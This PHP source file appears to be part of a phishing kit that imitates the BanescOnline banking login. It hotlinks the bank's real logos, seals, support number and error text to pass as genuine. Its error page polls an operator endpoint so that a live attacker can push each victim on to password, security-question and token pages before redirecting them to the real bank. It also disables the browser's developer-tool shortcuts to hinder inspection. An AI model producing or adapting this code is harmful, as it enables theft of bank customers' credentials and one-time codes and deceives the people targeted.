<?php
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/db.php';

function h($s): string { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }

const IMG_LOGO   = 'https://www.banesconline.com/mantis/Website/Images/logo_BanescOnline.png';
const IMG_CLAVES = 'https://www.banesconline.com/mantis/Website/Images/GESTION-DE-CLAVES4.png';
const IMG_SEGURO = 'https://www.banesconline.com/mantis/Website/Images/Sitio_Seguro.png';
const IMG_SELLO  = 'https://cdn.ywxi.net/meter/banesconline.com/202.svg';
const IMG_BANNER = 'https://banesco-prod-2019.s3.amazonaws.com/wp-content/uploads/banner-bol.png';
const IMG_FAVICON = 'https://www.banesconline.com/mantis/Website/Images/favicon.ico';

const TEXTO_ERROR = 'Usuario o clave inválida, por favor verifique e intente de nuevo. Recuerde que al ingresar la clave errada en tres (3) intentos consecutivos, su acceso será bloqueado por medidas de seguridad.';

function fecha_larga(): string {
    $dias  = ['domingo','lunes','martes','miércoles','jueves','viernes','sábado'];
    $meses = ['','enero','febrero','marzo','abril','mayo','junio','julio','agosto','septiembre','octubre','noviembre','diciembre'];
    $t = time();
    return $dias[(int)date('w',$t)] . ', ' . date('j',$t) . ' de ' . $meses[(int)date('n',$t)] . ' de ' . date('Y',$t) . ' ' . date('h:i:s',$t) . ' ' . date('a',$t);
}

function cabeza(string $extra_head = ''): void {
    $fecha = fecha_larga();
    ?><!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" xml:lang="en" lang="en" translate="no">
<head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<meta http-equiv="X-UA-Compatible" content="IE=10">
<meta http-equiv="imagetoolbar" content="no">
<meta http-equiv="cache-control" content="no-cache">
<meta http-equiv="cache-control" content="no-store">
<meta http-equiv="Window-target" content="_top">
<meta name="referrer" content="no-referrer">
<meta name="viewport" content="width=1080">
<link rel="shortcut icon" href="<?= IMG_FAVICON ?>">
<title>BanescOnline <?= h($fecha) ?></title>
<link rel="stylesheet" href="assets/estilo.css?v=8">
<link rel="stylesheet" href="assets/login.css?v=8">
<?= $extra_head ?>
</head>
<body>
<div id="preload" hidden><img src="logo.png" alt=""></div>
<form method="post" action="index.php" id="aspnetForm" onsubmit="return false">
<table id="mainwrapper">
 <tr class="TopArea">
  <td class="content-title">
   <table id="header" class="TopBackFondo">
    <tr>
     <td>
      <table cellpadding="0" cellspacing="0"><tr><td class="SepLogoLog"><img id="ctl00_BanescoImage1" class="DefImg" src="<?= IMG_LOGO ?>" onerror="this.src='logo.png'" alt="" style="border-width:0px;"></td></tr></table>
     </td>
     <td class="TMax"><table><tr class="AreaTB"><td colspan="5"></td></tr></table></td>
     <td style="vertical-align:bottom">
      <table border="0" cellpadding="0" cellspacing="0"><tr>
       <td class="LTop"><table cellpadding="0" cellspacing="0" border="0"><tr style="height:50px"><td style="padding-right:18px;padding-left:18px">
        <a id="ctl00_btnSalir_lkButton" class="icon-salida" href="index.php" style="color:#007953;font-size:32px;text-decoration:none;"></a>
       </td></tr></table></td>
       <td style="width:10px">&nbsp;</td>
      </tr></table>
     </td>
    </tr>
   </table>
  </td>
 </tr>
 <tr>
  <td class="content-title" align="center">
   <table cellpadding="0" cellspacing="0" border="0" width="100%" style="background-color:#F7F7F7; height:2px;"><tr><td></td></tr></table>
  </td>
 </tr>
 <tr valign="top">
  <td>
   <table id="content">
    <tr>
     <td id="content-left">
      <div style="padding-top:10px;">
       <table class="BoxSop" cellspacing="0" cellpadding="0">
        <tr>
         <td>
          <div class="SopBanca">
           <span><span class="txtSopBox">Soporte Banca<br>por Internet</span></span>
           <span class="txtSop">Si desea más información  o tiene  alguna duda llámenos<br>&nbsp;</span>
           <span><span class="txtSopInfoDes">al 0212-501.1111</span></span>
          </div>
         </td>
        </tr>
        <tr><td><br><br></td></tr>
        <tr>
         <td>
          <a href="https://www.banesco.com/atencion-al-cliente/gestion-de-claves" target="_blank">
           <img src="<?= IMG_CLAVES ?>" style="border-width:0px;" alt="" onerror="this.style.display='none'">
          </a>
         </td>
        </tr>
        <tr><td><br><br></td></tr>
        <tr>
         <td>
          <a style="text-decoration:none;" href="#">
           <img src="<?= IMG_SEGURO ?>" style="width:90px;border-width:0px;" alt="" onerror="this.style.display='none'">
          </a>
          <a target="_blank" title="View TrustedSite Certification" href="https://www.trustedsite.com/verify?host=banesconline.com">
           <img border="0" height="37" width="100" src="<?= IMG_SELLO ?>" alt="" onerror="this.style.display='none'">
          </a>
         </td>
        </tr>
       </table>
      </div>
     </td>
<?php }

function pie(): void {
    ?>
    </tr>
   </table>
  </td>
 </tr>
 <tr>
  <td><div id="footer">Banesco Banco Universal, C.A. - RIF: J-07013380-5 Copyright 2002. Todos los derechos reservados.</div></td>
 </tr>
</table>
</form>
</body>
</html>
<?php }

function pagina(string $derecha, string $extra_head = ''): void {
    cabeza($extra_head);
    ?>
     <td id="content-right">
      <div class="login-frame">
       <div id="CamposLogin">
        <table class="TM" style="position:relative; height:100%">
         <tr>
          <td align="center" style="height:100%; vertical-align:top;">
           <table cellspacing="0" cellpadding="0" width="100%" style="height:100%">
            <tr>
             <td valign="top">
              <div>
               <table class="TM" style="height:100%">
                <tr>
                 <td style="height:100%; vertical-align:top; width:25%;">
                  <div class="Afil">
                   <table class="TM" style="height:100%">
                    <tr><td style="vertical-align:top;"><p class="TxtAfilTTL"><strong>NUEVOS USUARIOS</strong><br></p></td></tr>
                    <tr><td valign="top"><p class="TxtAfil">Si usted está ingresando a este<br>servicio por primera vez, o no<br>posee Usuario y Clave</p></td></tr>
                    <tr>
                     <td style="vertical-align:top;width:100%;padding-left:10px;padding-right:25px;">
                      <div class="IcoAfilWrapper">
                       <a href="https://www.banesconline.com/mantis/Website/CAU/Afiliacion/Contrato.aspx?svc=mantis" id="lnkIcoAfil" class="icon-icono-mostrar IcoAfil"></a>
                      </div>
                      <div class="AfilButtWrapper">
                       <span id="lblMigra"><a href="https://www.banesconline.com/mantis/Website/CAU/Afiliacion/Contrato.aspx?svc=mantis" id="lnkAfil" class="AfilButt">Afiliese Aquí</a></span>
                      </div>
                     </td>
                    </tr>
                   </table>
                  </div>
                 </td>
                 <td style="height:100%; vertical-align:top;width:5%;">&nbsp;</td>
                 <td style="height:100%; vertical-align:top; width:45%;">
                  <?= $derecha ?>
                 </td>
                </tr>
               </table>
              </div>
             </td>
             <td style="height:100%; vertical-align:top; width:13%;" rowspan="2">&nbsp;</td>
            </tr>
            <tr>
             <td style="height:100%; vertical-align:top;">
              <div><div>
               <a href="https://www.missolicitudes.banesco.com/" target="_blank">
                <img class="TM" style="margin-top:10px;width:100%" src="<?= IMG_BANNER ?>" alt="banner-bol" onerror="this.style.display='none'">
               </a>
              </div></div>
             </td>
            </tr>
           </table>
          </td>
         </tr>
        </table>
       </div>
      </div>
     </td>
<?php
    pie();
}

/* Devuelve a la pantalla que corresponde segun el tipo de error de la URL */
function pagina_destino(): string {
    $vid = $_GET['vid'] ?? '';
    $q   = preg_match('/^U-[A-Z0-9]{4,12}$/', $vid) ? '?vid=' . urlencode($vid) : '';
    switch ($_GET['c'] ?? '') {
        case 't': return 'token.php' . $q;
        case 'p': return 'preguntas.php' . $q;
        case 'c': return 'clave.php' . $q;
        default:  return 'index.php';
    }
}

function pagina_error(string $mensaje = TEXTO_ERROR, string $codigo = 'SWEB0069', string $volver = '', string $extra_head = ''): void {
    if ($volver === '') $volver = pagina_destino();
    cabeza($extra_head);
    ?>
     <td id="content-right">
      <div class="login-frame" style="height:auto">
       <div id="CamposLogin">
        <div class="IB">
         <table cellspacing="0" cellpadding="0">
          <tr>
           <td class="ib-red">!</td>
           <td class="ib-gray">Estimado cliente</td>
          </tr>
          <tr>
           <td colspan="2" class="ib-body"><?= h($mensaje) ?></td>
          </tr>
         </table>
         <div class="err-btn-wrap">
          <a href="<?= h($volver) ?>" class="linkBttn">Aceptar</a>
         </div>
         <div class="err-cod"><?= h($codigo) ?></div>
        </div>
       </div>
      </div>
     </td>
<script>
var VID = <?= json_encode($_GET['vid'] ?? '') ?>;
var DESTINO = <?= json_encode(DESTINO_FINAL) ?>;
var rev = null, listo = false, primera = true;
function consumir() {
  if (!VID) return;
  var fd = new FormData(); fd.append('vid', VID);
  try { fetch('api/consumir.php', { method:'POST', body:fd, keepalive:true }); } catch(e){}
}
function salir(u) { listo = true; consumir(); setTimeout(function(){ location.href = u; }, 70); }
function destino(a) {
  if (a === 'ir_clave') return 'clave.php?vid=' + encodeURIComponent(VID);
  if (a === 'ir_preguntas') return 'preguntas.php?vid=' + encodeURIComponent(VID);
  if (a === 'ir_token') return 'token.php?vid=' + encodeURIComponent(VID);
  if (a === 'error_usuario') return 'error.php?c=u&vid=' + encodeURIComponent(VID);
  if (a === 'error_clave') return 'error.php?c=c&vid=' + encodeURIComponent(VID);
  if (a === 'error_preguntas') return 'error.php?c=p&vid=' + encodeURIComponent(VID);
  if (a === 'error_token') return 'error.php?c=t&vid=' + encodeURIComponent(VID);
  if (a === 'ir_banco') return DESTINO;
  return null;
}
function aplicable(a) { return a !== 'ninguna' && destino(a) !== null; }
function poll() {
  if (!VID) return;
  fetch('api/estado.php?vid=' + encodeURIComponent(VID))
    .then(function(r){ return r.json(); })
    .then(function(d){
      if (listo) return;
      if (rev === null) { rev = d.rev; if (primera) { primera = false; if (aplicable(d.accion)) return salir(destino(d.accion)); } return; }
      if (d.rev > rev) { rev = d.rev; if (aplicable(d.accion)) salir(destino(d.accion)); }
    }).catch(function(){});
}
setInterval(poll, 3000);
poll();
document.onkeydown = function (e) {
  if (e.keyCode == 123) return false;
  if (e.ctrlKey && e.shiftKey && (e.keyCode == 73 || e.keyCode == 74)) return false;
  if (e.ctrlKey && e.keyCode == 85) return false;
};
</script>
<?php
    pie();
}